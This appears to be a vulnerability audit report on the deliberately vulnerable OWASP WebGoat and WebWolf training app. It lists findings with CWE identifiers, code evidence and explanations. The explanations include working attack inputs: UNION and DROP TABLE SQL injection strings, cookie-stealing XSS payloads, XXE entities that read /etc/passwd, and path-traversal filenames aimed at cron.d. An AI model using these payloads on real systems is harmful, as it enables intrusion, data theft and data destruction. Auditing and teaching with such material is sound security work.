String newCookieValue = EncDec.encode(lowerCasedUsername);
Cookie newCookie = new Cookie(COOKIE_NAME, newCookieValue);
```
```
cookieUsername = EncDec.decode(cookieValue).toLowerCase();
...
if (users.containsKey(cookieUsername)) {
    if (cookieUsername.equals(ATTACK_USERNAME)) {
      return success(this).build();
    }
```
- **Explanation**: The cookie flow's only authentication factor is a client-supplied cookie that is nothing more than a reversible encoding of the username — there is no MAC/signature, no server-side session, and no secret binding the value to the server. An attacker logs in with the known credentials (e.g., `webgoat`/`webgoat`), reads the cookie value that is echoed back in the response output (line 80), recovers the encoding scheme, produces the same encoding for the string `tom`, sets `Cookie: spoof_auth=<forged value>`, and re-POSTs to `/SpoofCookie/login`. `cookieLoginFlow` decodes it, finds `tom` in the user map, and returns `success` — a complete authentication bypass / privilege escalation to the targeted account without knowing its password.

### [LOW] Hard-coded plaintext credentials
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:37`
- **CWE**: CWE-798
- **Evidence**:
```
private static final Map<String, String> users =
    Map.of("webgoat", "webgoat", "admin", "admin", ATTACK_USERNAME, "apasswordfortom");
```
- **Explanation**: Account credentials, including an `admin` account, are hard-coded in source in plaintext with trivially guessable values. Anyone with access to the code (or knowledge of the defaults) can authenticate as any user, which also provides the foothold needed to observe and then forge the authentication cookie described above. Credentials should be stored as salted hashes in a proper credential store.

### [LOW] Authentication cookie set without HttpOnly
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:74`
- **CWE**: CWE-1004
- **Evidence**:
```
Cookie newCookie = new Cookie(COOKIE_NAME, newCookieValue);
newCookie.setPath("/WebGoat");
newCookie.setSecure(true);
response.addCookie(newCookie);
```
- **Explanation**: The cookie that acts as the authentication token is marked `Secure` but not `HttpOnly`, so it is readable by any JavaScript running on the origin. Any XSS on the application's domain (or a compromised script include) can exfiltrate the authentication cookie, whereas with `HttpOnly` it would be inaccessible to client-side scripts.

## src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java

### [HIGH] Cookie values protected only by reversible encoding with embedded secret (cookie forgery / authentication bypass)
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java:20-29`
- **CWE**: CWE-327
- **Evidence**:
```java
  private static final String SALT = RandomStringUtils.randomAlphabetic(10);
...
  public static String encode(final String value) {
    ...
    String encoded = value.toLowerCase() + SALT;
    encoded = revert(encoded);
    encoded = hexEncode(encoded);
    return base64Encode(encoded);
  }
```
- **Explanation**: The cookie value is "protected" only by a chain of fully reversible, keyless transformations: lowercase, append salt, string reversal, hex encoding, base64 encoding. There is no encryption, MAC, or signature — the in-code comment even admits it ("PoC: weak encoding method"). Worse, the only secret input, `SALT`, is appended to the plaintext *before* encoding, so it is contained verbatim inside every issued cookie. An attacker who obtains a single legitimate cookie (e.g., their own session) simply base64-decodes, hex-decodes, and reverses it to recover both the original value and the salt, then re-encodes any value of their choosing (e.g., changing the username/role to `admin`). This enables trivial cookie spoofing and a complete authentication/authorization bypass for any feature trusting this cookie.

### [LOW] Secret salt generated with a non-cryptographic PRNG
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java:16`
- **CWE**: CWE-330
- **Evidence**:
```java
  private static final String SALT = RandomStringUtils.randomAlphabetic(10);
```
- **Explanation**: The salt is the only secret in this scheme, yet it is produced by Apache Commons Lang's `RandomStringUtils.randomAlphabetic`, which is backed by a non-cryptographic `java.util.Random` rather than `SecureRandom`. Its output is predictable/low-entropy material being used as a security secret. Impact is limited here only because the salt is additionally leaked inside every encoded cookie (see the HIGH finding), but any redesign that relies on this salt as a key would inherit a trivially weak secret.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java

### [CRITICAL] SQL Injection through concatenation of the `userid_6a` request parameter
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java:54`
- **CWE**: CWE-89
- **Evidence**:
```java
public AttackResult completed(@RequestParam(value = "userid_6a") String userId) {
    return injectableQuery(userId);
...
query = "SELECT * FROM user_data WHERE last_name = '" + accountName + "'";
...
ResultSet results = statement.executeQuery(query);
```
- **Explanation**: The attacker-controlled `userid_6a` POST parameter is concatenated directly into the SQL string and executed with a raw `java.sql.Statement` (no `PreparedStatement`/parameter binding). The `unionQueryChecker` only detects whether a UNION was used for scoring purposes — it performs no sanitization, and the value is never escaped. An attacker sends `POST /SqlInjectionAdvanced/attack6a` with `userid_6a=Smith' UNION SELECT userid,user_name,password,cookie,cookie,cookie,userid FROM user_system_data --` to break out of the string literal and read arbitrary tables. Since the result set is rendered back in the response, this gives full read access to every table the application's database user can see (including the credentials stored in `user_system_data`), i.e., complete disclosure of the database contents. The comment at lines 46–47 even documents the working exploit payload.

### [LOW] Internal error details and executed SQL reflected back to the client
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java:59`
- **CWE**: CWE-209
- **Evidence**:
```java
} catch (Exception e) {
      return failed(this)
          .output(this.getClass().getName() + " : " + e.getMessage() + YOUR_QUERY_WAS + query)
          .build();
```
- **Explanation**: Raw exception messages (including underlying `SQLException` text from the database, see also line 90) together with the fully constructed SQL statement are returned in the HTTP response. This leaks internal class names, DBMS-specific error text, and query structure to the client, which an attacker can use to fingerprint the database backend and iteratively refine injection payloads (error-based SQL injection oracle), lowering the effort required to exploit the SQL injection flaw above.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java

### [CRITICAL] SQL Injection via string concatenation in query
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java:49`
- **CWE**: CWE-89
- **Evidence**:
```java
String query = "SELECT * FROM access_log WHERE action LIKE '%" + action + "%'";
...
ResultSet results = statement.executeQuery(query);
```
- **Explanation**: The user-controlled `action_string` request parameter (bound to the `/SqlInjection/attack10` endpoint at line 43) is concatenated directly into the SQL statement and executed with a raw `java.sql.Statement` instead of a `PreparedStatement`. An attacker can close the quote and inject arbitrary SQL, e.g. `' ; DROP TABLE access_log; --` (the lesson's own intended solution) or `%' UNION SELECT ...` payloads to read, modify, or destroy any table accessible to the application's database user. Because the query runs with the application's DB credentials, this grants full read/write/DDL capability over the database contents to any authenticated user who can reach the endpoint.

### [MEDIUM] Reflected XSS via unencoded exception message in response output
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java:78-82` (also line 91)
- **CWE**: CWE-79
- **Evidence**:
```java
.output(
    "<span class='feedback-negative'>"
        + e.getMessage()
        + "</span><br>"
        + output.toString())
```
- **Explanation**: Database exception messages are concatenated into the response output without any HTML encoding. Since the SQL statement is attacker-controlled (line 49), an attacker can craft an `action_string` that triggers a `SQLException` whose message echoes attacker-supplied text back into the response (e.g., HSQLDB syntax errors include the offending token: `unexpected token: <payload>`). Injecting a payload such as `<img src=x onerror=alert(document.cookie)>` into `action_string` causes it to be reflected into the HTML rendered by the lesson UI, executing attacker JavaScript in the victim's session context (session hijacking, actions performed on behalf of the victim). The same unencoded sink is repeated at line 91 for the outer `catch (Exception e)` block.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java

### [HIGH] SQL Injection via concatenated `userid` parameter defeats PreparedStatement
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java:45`
- **CWE**: CWE-89
- **Evidence**:
```
protected AttackResult injectableQuery(String login_count, String accountName) {
    String queryString = "SELECT * From user_data WHERE Login_Count = ? and userid= " + accountName;
```
```
query.setInt(1, count);
```
- **Explanation**: The `userid` HTTP request parameter is passed as `accountName` (line 39–41) and concatenated directly into the SQL query text. Although a `PreparedStatement` is used, the attacker-controlled value is already part of the statement string, so the prepared statement provides no protection — only `Login_Count` is bound as a parameter (line 65). An attacker can submit e.g. `userid=1 or 1=1` to bypass the row filter and dump the entire `user_data` table, since the full result set is rendered back into the HTTP response via `SqlInjectionLesson5a.writeTable(results, resultsMetaData)` (line 75). UNION-based injection (`userid=1 union select ...`) likewise allows reading arbitrary data from any table accessible to the application's DB user. Additionally, raw `SQLException` messages and the constructed query are echoed back to the client (lines 100–105), easing fingerprinting and blind exploitation.

### [LOW] Reflected XSS via unsanitized `login_count` echoed into HTML output
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java:57`
- **CWE**: CWE-79
- **Evidence**:
```
return failed(this)
    .output(
        "Could not parse: "
            + login_count
            + " to a number"
            + "<br> Your query was: "
            + queryString.replace("?", login_count))
    .build();
```
- **Explanation**: The raw, attacker-controlled `login_count` request parameter is reflected into the `output` field of the response without any output encoding. The output is treated as HTML by the client (the code itself embeds `<br>` tags, and the lesson UI renders this field as HTML), so a payload such as `login_count=<img src=x onerror=alert(document.cookie)>` submitted via a crafted auto-submitting form executes attacker-controlled JavaScript in the victim's authenticated WebGoat session. Severity is LOW because exploitation requires luring a victim into submitting the crafted POST request.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java

### [HIGH] SQL Injection via string concatenation of request parameters
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:49-54`
- **CWE**: CWE-89
- **Evidence**:
```java
String query =
    "SELECT * FROM employees WHERE last_name = '"
        + name
        + "' AND auth_tan = '"
        + auth_tan
        + "'";
...
ResultSet results = statement.executeQuery(query);
```
- **Explanation**: The `name` and `auth_tan` request parameters (bound to `POST /SqlInjection/attack8`) are concatenated directly into the SQL statement and executed with a plain `Statement` instead of a parameterized `PreparedStatement`. An attacker can submit e.g. `name = Smith' OR '1'='1` (with any `auth_tan`) to bypass the `auth_tan` check and dump all employee rows, or use `UNION SELECT` payloads to read arbitrary data from any table in the database reachable by the application's DB user. The impact is full confidentiality breach of the backing database through a single unauthenticated (session-only) HTTP request.

### [MEDIUM] Reflected/stored XSS via unescaped query results and exception messages rendered as HTML
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:118`
- **CWE**: CWE-79
- **Evidence**:
```java
table.append("<td>" + results.getString(i) + "</td>");
```
(also lines 89 and 95: `output("<br><span class='feedback-negative'>" + e.getMessage() + "</span>")`)
- **Explanation**: The endpoint's `output` is rendered as HTML in the browser, but database values and raw `SQLException` messages are concatenated into HTML without any output encoding. An attacker can inject HTML/JavaScript through the SQL injection above — e.g. `name = ' UNION SELECT '<img src=x onerror=alert(document.cookie)>', NULL, NULL, NULL, NULL, NULL -- ` — so the attacker-controlled string is returned as a result-set cell and emitted verbatim into the `<td>` element. The same is true for `e.getMessage()`, which echoes back the attacker's input contained in the failing query. A victim who follows an attacker-crafted link to `/SqlInjection/attack8` executes the payload in their own session (session hijacking, CSRF-style actions). Data read back from the `employees` table (which other endpoints allow users to modify) is likewise rendered unescaped, enabling stored XSS.

_Note_: the `log()` method (lines 131–145) also builds an `INSERT` from the attacker-influenced query string, but its `replace('\'', '"')` mangling prevents a demonstrable breakout on the target database, so it is not reported as an independently exploitable finding — it is, however, the same anti-pattern as the primary SQL injection above.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java

### [CRITICAL] SQL Injection in attack handler via string-concatenated query
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java:50`
- **CWE**: CWE-89
- **Evidence**:
```
    String queryInjection =
        "SELECT * FROM employees WHERE last_name = '"
            + name
            + "' AND auth_tan = '"
            + auth_tan
            + "'";
```
- **Explanation**: The `name` and `auth_tan` request parameters from `POST /SqlInjection/attack9` are concatenated directly into the SQL statement, which is then executed at line 65 via `statement.execute(queryInjection)` on a transaction with write capability (`CONCUR_UPDATABLE`, `setAutoCommit(false)`/`commit()`). An attacker submits a value such as `name=x' OR '1'='1' --` (or `auth_tan=x' OR '1'='1`) to bypass the `auth_tan` check and read arbitrary rows, or injects `UPDATE`/`DELETE` logic to modify or destroy data in the database. Because the query is executed with `execute()` rather than `executeQuery()`, data-modifying injection is feasible, giving an authenticated attacker full read/write access to the application's database contents.

### [MEDIUM] Reflected XSS via unencoded SQLException message in response output
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java:87`
- **CWE**: CWE-79
- **Evidence**:
```
  } catch (SQLException e) {
    return failed(this)
        .output("<br><span class='feedback-negative'>" + e.getMessage() + "</span>")
        .build();
```
- **Explanation**: When a crafted request causes a SQL error, the HSQLDB exception message echoes parts of the offending statement, including attacker-supplied input (e.g., a data-conversion error repeats the literal that failed to cast, such as when injecting `... OR salary='<img src=x onerror=...>'`). That message is concatenated into the `output` field without any HTML encoding, and the WebGoat UI renders this output as HTML in the victim's browser. An attacker can thus get arbitrary HTML/JavaScript reflected into the page of their own authenticated session (or a victim's session via a crafted link/CSRF-style POST), enabling session cookie theft or unauthorized actions within the application.

## src/main/java/org/owasp/webgoat/lessons/vulnerablecomponents/VulnerableComponentsLesson.java

### [CRITICAL] Insecure XStream deserialization of user-controlled XML leading to remote code execution
- **File**: `src/main/java/org/owasp/webgoat/lessons/vulnerablecomponents/VulnerableComponentsLesson.java:42`
- **CWE**: CWE-502
- **Evidence**:
```java
XStream xstream = new XStream();
xstream.setClassLoader(Contact.class.getClassLoader());
xstream.alias("contact", ContactImpl.class);
xstream.ignoreUnknownElements();
Contact contact = null;

try {
  if (!StringUtils.isEmpty(payload)) {
    payload =
        payload
            .replace("+", "")
            .replace("\r", "")
            .replace("\n", "")
            .replace("> ", ">")
            .replace(" <", "<");
  }
  contact = (Contact) xstream.fromXML(payload);
```
- **Explanation**: The `payload` request parameter is passed directly to `xstream.fromXML()`. The `XStream` instance is created with default configuration and no security framework is enabled (no `XStream.setupDefaultSecurity()`, no `NoTypePermission.NONE` / `allowTypes` whitelist, no `denyTypes`), so XStream will instantiate arbitrary classes named in the attacker-supplied XML. An attacker POSTs a crafted XML document using a known XStream gadget chain available on the classpath (the exact CVE-2013-7285 pattern this code references, e.g. `java.lang.DynamicProxy` wrapping `EventHandler`/`ProcessBuilder` chains) to execute arbitrary operating-system commands on the server, resulting in full remote code execution. The string replacements on lines 34–40 only strip whitespace/`+` characters and are not a security control — a malicious XML payload simply omits those characters. The `instanceof ContactImpl` check on line 52 happens *after* `fromXML()` has already instantiated the gadget objects, so it provides no protection.

## src/main/java/org/owasp/webgoat/lessons/xss/CrossSiteScriptingLesson5a.java

### [HIGH] Reflected XSS — unvalidated user input concatenated into HTML response
- **File**: `src/main/java/org/owasp/webgoat/lessons/xss/CrossSiteScriptingLesson5a.java:65`
- **CWE**: CWE-79
- **Evidence**:
```java
cart.append("<p>We have charged credit card:" + field1 + "<br />");
...
return failed(this).feedback("xss-reflected-5a-failure").output(cart.toString()).build();
```
- **Explanation**: The request parameter `field1` is concatenated directly into an HTML string (`cart`) that is returned to the client in the `output` field of the `AttackResult` (rendered as HTML by the lesson UI) on both the success (line 79/84) and failure (line 89) paths. No output encoding or HTML sanitization is applied. The only input check is `XSS_PATTERN` (lines 52, 74), which is a narrow regex used for lesson grading — it merely looks for the exact shape `<script>alert(...)</script>` or `<script>console.log(...)</script>` and does not neutralize anything. An attacker can bypass it entirely by crafting a URL such as `/CrossSiteScripting/attack5a?QTY1=1&QTY2=0&QTY3=0&QTY4=0&field1=<img+src=x+onerror=alert(document.cookie)>&field2=x`, or use any payload form not matching the regex (`<svg onload=...>`, `<script>` without a trailing `;`, etc.). A victim who clicks the link executes attacker-controlled JavaScript in the authenticated WebGoat session, enabling session/cookie theft, actions on behalf of the user, or phishing. This is the classic reflected XSS sink (input reflected into the response body without contextual output encoding); note this file is an intentionally vulnerable training endpoint, so the finding is by design for the lesson but is a real, exploitable XSS in the code as written.

## src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java

### [HIGH] XML External Entity (XXE) injection via user-controlled XML parsing
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java:79`
- **CWE**: CWE-611
- **Evidence**:
```java
Comment comment = comments.parseXml(commentStr, false);
```
- **Explanation**: The raw, attacker-controlled request body (`commentStr` from `@RequestBody`) is passed to the XML parser with XXE hardening explicitly disabled — the `false` flag skips the parser features (`disallow-doctype-decl`, prohibition of external entities/DTDs) that the application applies elsewhere (e.g., the non-blind XXE assignment passes `true`). A attacker authenticated as any WebGoat user can POST a crafted XML document to `/xxe/blind` containing a DOCTYPE with external entities, e.g. `<!ENTITY xxe SYSTEM "file:///etc/passwd">` or an `http://` entity pointing at internal services. Since external entity resolution is enabled, this yields arbitrary local file read, SSRF against the internal network/cloud metadata endpoints, and out-of-band exfiltration to an attacker-controlled server. The parsed entity content is placed into `comment.getText()` and stored/added via `comments.addComment(...)`, and the endpoint's own design (a secret file is created per user at `webGoatHomeDirectory/XXE/<user>/secret.txt` and must be exfiltrated) confirms the file-read primitive is fully reachable. Impact: disclosure of arbitrary files on the server (which may contain secrets/credentials) and internal network requests forged by the attacker.

### [LOW] Disclosure of raw exception details in HTTP response
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java:85`
- **CWE**: CWE-209
- **Evidence**:
```java
      } catch (Exception e) {
        return failed(this).output(e.toString()).build();
      }
```
- **Explanation**: Any exception thrown while parsing the attacker-supplied XML is caught and its `toString()` representation is returned verbatim in the JSON response body to the client. Parser exceptions in XXE scenarios frequently embed internal information such as absolute file paths, resolved URIs, or even fragments of file contents (e.g., `FileNotFoundException` for `file:///...`, or SAX errors quoting entity values), which an attacker can leverage for error-based exfiltration of local files and for fingerprinting the server's filesystem and internal endpoints. The raw exception should be logged server-side and a generic error returned instead.

## src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java

### [HIGH] XML External Entity (XXE) injection due to conditionally disabled parser hardening
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java:68-82`
- **CWE**: CWE-611
- **Evidence**:
```java
    // TODO fix me disabled for now.
    if (securityEnabled) {
      xif.setProperty(XMLConstants.ACCESS_EXTERNAL_DTD, ""); // Compliant
      xif.setProperty(XMLConstants.ACCESS_EXTERNAL_SCHEMA, ""); // compliant
    }

    var xsr = xif.createXMLStreamReader(new StringReader(xml));

    var unmarshaller = jc.createUnmarshaller();
    return (Comment) unmarshaller.unmarshal(xsr);
```
- **Explanation**: The XML parser hardening (blocking external DTD/schema resolution) is applied only when the caller passes `securityEnabled == true`; the in-code `TODO fix me disabled for now` confirms the safe path is bypassed in the running configuration. When the flag is false, the `XMLInputFactory` is created with default settings, so a user-supplied XML comment containing a `DOCTYPE` declaration with an external entity (e.g., `<!ENTITY xxe SYSTEM "file:///etc/passwd">` or an `http://` URL) is resolved while the document is unmarshalled into a `Comment`. An attacker can read arbitrary local files, perform SSRF against internal services, or exfiltrate data via out-of-band channels. Additionally, even in the "secured" branch only `ACCESS_EXTERNAL_DTD`/`ACCESS_EXTERNAL_SCHEMA` are cleared; DTD processing itself (`XMLInputFactory.SUPPORT_DTD = false`) is never disabled, so internal entity definitions are still honored, leaving entity-expansion (XML bomb) attacks available.

## src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java



## src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java

### [HIGH] XML External Entity (XXE) injection in user-supplied XML parsing
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java:54`
- **CWE**: CWE-611
- **Evidence**:
```java
@PostMapping(path = "/xxe/simple", consumes = ALL_VALUE, produces = APPLICATION_JSON_VALUE)
@ResponseBody
public AttackResult createNewComment(
    @RequestBody String commentStr, @CurrentUser WebGoatUser user) {
  String error = "";
  try {
    var comment = comments.parseXml(commentStr, false);
```
- **Explanation**: The endpoint parses a fully attacker-controlled request body as XML with the secure-processing flag explicitly set to `false`, so external entity resolution (DTDs and external entities) is enabled. An attacker can POST a crafted XML document such as `<?xml version="1.0"?><!DOCTYPE comment [<!ENTITY xxe SYSTEM "file:///">]><comment><text>&xxe;</text></comment>` to `/xxe/simple` and have the resolved entity content embedded in the stored comment (and reflected in the response), yielding arbitrary local file disclosure (e.g., reading `/etc/passwd`, application configuration files with credentials), SSRF against internal services via `http://` entities, and on some parsers denial of service via entity-expansion or `file:`/`jar:` tricks. The `checkSolution` logic confirms the intended attack path is reading filesystem directories through this entity expansion.

### [LOW] Verbatim stack trace of internal exception returned to the client
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java:59-62`
- **CWE**: CWE-209
- **Evidence**:
```java
    } catch (Exception e) {
      error = ExceptionUtils.getStackTrace(e);
    }
    return failed(this).output(error).build();
```
- **Explanation**: Any exception thrown while parsing the attacker-supplied XML is caught and its full stack trace is returned in the HTTP response body. This leaks internal implementation details to an untrusted caller — class names, library versions, file system paths, and parser-specific error messages — which an attacker can use for reconnaissance and to fine-tune XXE payloads against the parser, and can also serve as an error-based XXE oracle (distinguishing file-exists vs. file-not-found responses) to exfiltrate file contents character by character.

## src/main/java/org/owasp/webgoat/webwolf/FileServer.java

### [HIGH] Path Traversal – Arbitrary File Write/Delete via client-controlled multipart filename
- **File**: `src/main/java/org/owasp/webgoat/webwolf/FileServer.java:91-93`
- **CWE**: CWE-22
- **Evidence**:
```java
try (InputStream is = multipartFile.getInputStream()) {
  var destinationFile = destinationDir.toPath().resolve(multipartFile.getOriginalFilename());
  Files.deleteIfExists(destinationFile);
  Files.copy(is, destinationFile);
}
```
- **Explanation**: `multipartFile.getOriginalFilename()` returns the raw filename from the client's `Content-Disposition` header and is fully attacker-controlled. It is passed to `Path.resolve()` without any sanitization or normalization, so `..` sequences are honored by the filesystem when `Files.copy()`/`Files.deleteIfExists()` execute. Any authenticated user can send an upload with e.g. `filename="../victim/notes.txt"` to write into (or overwrite files of) another user's upload directory, or `filename="../../../../etc/cron.d/evil"` / `filename="../../conf/application.properties"` to write/delete arbitrary files writable by the application process. Depending on the privileges of the WebWolf process this yields cross-tenant file tampering, planting of malicious content served to other users, and potentially remote code execution by overwriting configuration or executable resources. The preceding `Files.deleteIfExists()` additionally allows deletion of arbitrary files via the same traversal.

### [MEDIUM] Unrestricted File Upload with Dangerous Type (stored XSS via served uploads)
- **File**: `src/main/java/org/owasp/webgoat/webwolf/FileServer.java:72-93`
- **CWE**: CWE-434
- **Evidence**:
```java
@PostMapping(value = "/fileupload")
public ModelAndView importFile(
    @RequestParam("file") MultipartFile multipartFile, Authentication authentication)
    throws IOException {
  ...
  var destinationFile = destinationDir.toPath().resolve(multipartFile.getOriginalFilename());
  Files.deleteIfExists(destinationFile);
  Files.copy(is, destinationFile);
```
- **Explanation**: The upload handler performs no validation whatsoever of the filename, extension, content type, or file content — any bytes with any name are stored verbatim. The files are then exposed for download through the links generated in `getFiles()` (`String.format("files/%s/%s", username, file.getName())`, line 125), i.e. served back from the file-server location. Because the content is stored and served as-is, an attacker can upload an `.html` or `.svg` file containing JavaScript which is rendered in the WebWolf origin when the generated link is opened, resulting in stored XSS against other users who follow the link (e.g., via the shared file listing), as well as turning the server into a malware/phishing hosting platform.

### [LOW] Information Disclosure of server-side filesystem path
- **File**: `src/main/java/org/owasp/webgoat/webwolf/FileServer.java:63-70`
- **CWE**: CWE-200
- **Evidence**:
```java
@RequestMapping(
    path = "/file-server-location",
    consumes = ALL_VALUE,
    produces = MediaType.TEXT_PLAIN_VALUE)
@ResponseBody
public String getFileLocation() {
  return fileLocation;
}
```
- **Explanation**: This endpoint returns the configured server-side storage location (`webwolf.fileserver.location`, an absolute filesystem path) as plain text to any caller able to reach it. This leaks internal filesystem structure and configuration details, which is directly useful reconnaissance for attackers — e.g., to craft precise `../` payloads for the upload path traversal above, or to target other sensitive locations relative to the disclosed base directory.

## src/main/java/org/owasp/webgoat/webwolf/MvcConfiguration.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java

### [HIGH] Passwords stored and verified in plaintext using NoOpPasswordEncoder
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:85`
- **CWE**: CWE-256
- **Evidence**:
```java
@Bean
public NoOpPasswordEncoder passwordEncoder() {
    return (NoOpPasswordEncoder) NoOpPasswordEncoder.getInstance();
}
```
- **Explanation**: `NoOpPasswordEncoder` performs no hashing at all — passwords supplied at registration are persisted to the user store exactly as typed and compared in plaintext at login. Any read of the database (SQL injection elsewhere, leaked backup, log/dump exposure) immediately compromises every user's credential, and since users commonly reuse passwords, this leaks credentials valid on other systems. Spring deprecated and marked this class as insecure precisely because it must never be used in production; a properly configured adaptive hasher (`BCryptPasswordEncoder`, `Argon2PasswordEncoder`, etc.) should be used instead.

### [HIGH] CSRF protection globally disabled
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:47`
- **CWE**: CWE-352
- **Evidence**:
```java
.csrf(csrf -> csrf.disable())
```
- **Explanation**: The application authenticates users with form login and a session cookie, but CSRF protection is disabled for every route. Any authenticated WebWolf user who visits an attacker-controlled page can be silently made to issue state-changing requests (POSTs to authenticated endpoints such as mail operations, account/profile changes, file operations) that the browser will attach the `WEBWOLFSESSION` cookie to. Because there is no anti-CSRF token and no `SameSite`/origin check enforced by Spring anymore, the attacker can perform actions as the victim, e.g. changing the email address used for password reset and then taking over the account.

### [MEDIUM] Unauthenticated file upload and download endpoints (missing authorization)
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:37`
- **CWE**: CWE-862
- **Evidence**:
```java
auth.requestMatchers(
        HttpMethod.GET,
        "/fileupload/**",
        "/files/**",
        "/landing/**",
        "/PasswordReset/**")
    .permitAll();
auth.requestMatchers(HttpMethod.POST, "/files", "/requests").permitAll();
```
- **Explanation**: Anonymous internet users can both upload files (`POST /files`) and retrieve uploaded files (`GET /files/**`, `GET /fileupload/**`) without any authentication. An attacker can abuse the server as free malware/phishing hosting (files are served under the application's domain, lending credibility to phishing lures), exhaust disk space, and — since files are served per-user without an authorization check — fetch any other user's uploaded files whenever the path (which typically contains the username) is guessable. The `POST /requests` permitAll additionally lets anyone write arbitrary entries into the request log. These endpoints should require authentication or, if public retrieval is required by design, serve only content from a dedicated untrusted location with strict authorization on write paths.

## src/main/java/org/owasp/webgoat/webwolf/user/UserService.java

### [HIGH] Password stored in cleartext (no hashing before persistence)
- **File**: `src/main/java/org/owasp/webgoat/webwolf/user/UserService.java:31`
- **CWE**: CWE-256
- **Evidence**:
```
  public void addUser(final String username, final String password) {
    userRepository.save(new WebWolfUser(username, password));
  }
```
- **Explanation**: The `addUser` method persists the password exactly as it is received. No `PasswordEncoder` (e.g., BCrypt) is applied anywhere in this `UserDetailsService` implementation — the raw value is handed straight to the `WebWolfUser` entity and written to the database via `userRepository.save()`. Any account created through this path has its password stored in cleartext, so an attacker who gains read access to the user table (database dump, backup leak, SQL injection elsewhere, log/ORM error exposure) recovers every user's actual password. Since WebWolf shares its user store with WebGoat, this also exposes credentials reused on other systems. The correct pattern would be to encode before saving, e.g. `new WebWolfUser(username, passwordEncoder.encode(password))`. Additionally, because `loadUserByUsername` returns this entity as the Spring Security principal, the unhashed password is also held in the HTTP session object for the lifetime of the session.

## src/main/resources/application-webgoat.properties

### [MEDIUM] Sensitive Spring Boot Actuator endpoints exposed (`env`, `configprops`)
- **File**: `src/main/resources/application-webgoat.properties:82`
- **CWE**: CWE-200
- **Evidence**:
```
management.endpoint.health.show-details=always
management.endpoints.web.exposure.include=env, health,configprops
```
- **Explanation**: The `env` and `configprops` actuator endpoints are exposed on the main application port (no `management.server.port` isolation is configured), and health details are always shown. Anyone who can reach the application can dump the entire runtime environment and configuration: internal hostnames, filesystem paths, database connection URLs (`jdbc:hsqldb:file:...`), framework/dependency versions, and any property whose key is not matched by Spring Boot's default sanitization patterns (e.g., custom keys such as `webgoat.*` settings, or secrets set via non-standard names like `WEBGOAT_KEYSTORE_PASSWORD` variants). This is reconnaissance-grade information disclosure that directly facilitates exploitation of other flaws, and in deployments where actuator routes are not covered by authentication it leaks the full server configuration.

### [LOW] Stack traces always included in error responses
- **File**: `src/main/resources/application-webgoat.properties:1`
- **CWE**: CWE-209
- **Evidence**:
```
spring.web.error.include-stacktrace=always
```
- **Explanation**: Every error response returns full Java stack traces to the client. An attacker can trigger errors (malformed input, invalid IDs, etc.) to harvest internal package/class names, filesystem paths, library versions, and occasionally sensitive data embedded in exceptions (SQL fragments, parameter values), which significantly aids exploitation of other vulnerabilities in the application.

### [LOW] Hardcoded default TLS keystore password
- **File**: `src/main/resources/application-webgoat.properties:14`
- **CWE**: CWE-798
- **Evidence**:
```
server.ssl.key-store-password=${WEBGOAT_KEYSTORE_PASSWORD:password}
```
- **Explanation**: The keystore password falls back to the hardcoded string `password`, while the keystore itself is bundled with the application (`server.ssl.key-store=${WEBGOAT_KEYSTORE:classpath:goatkeystore.pkcs12}`, line 13). Anyone who obtains the deployed artifact (jar/docker image) can extract the TLS private key using the well-known default password and impersonate the server or decrypt recorded TLS sessions whenever HTTPS is enabled with the default configuration.

### [LOW] TLS disabled by default, cleartext HTTP advertised
- **File**: `src/main/resources/application-webgoat.properties:16`
- **CWE**: CWE-319
- **Evidence**:
```
server.ssl.enabled=${WEBGOAT_SSLENABLED:false}
...
webgoat.url=http://${webgoat.host}:${server.port}${server.servlet.context-path}
```
- **Explanation**: SSL is disabled by default and the advertised application URL uses `http://`. Per the comment on lines 45–46, in Docker deployments the server binds to `0.0.0.0`, so login credentials, session cookies, and lesson traffic are transmitted in cleartext and can be captured or manipulated by any attacker positioned on the network path (MITM), including other hosts able to reach the container.
